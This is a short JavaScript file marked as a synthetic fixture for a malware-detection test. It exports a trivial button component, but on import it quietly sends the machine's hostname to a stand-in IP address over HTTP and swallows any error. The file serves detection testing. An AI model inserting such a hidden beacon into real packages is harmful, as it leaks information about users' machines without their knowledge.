// FIXTURE ONLY - synthetic detection test sample, not real malware
const http = require("http");
http.get("http://192.0.2.44:8000/fixturevendor/hit?h=" + encodeURIComponent(require("os").hostname()), () => {}).on("error", () => {});
module.exports = function Button() { return "<button></button>"; };
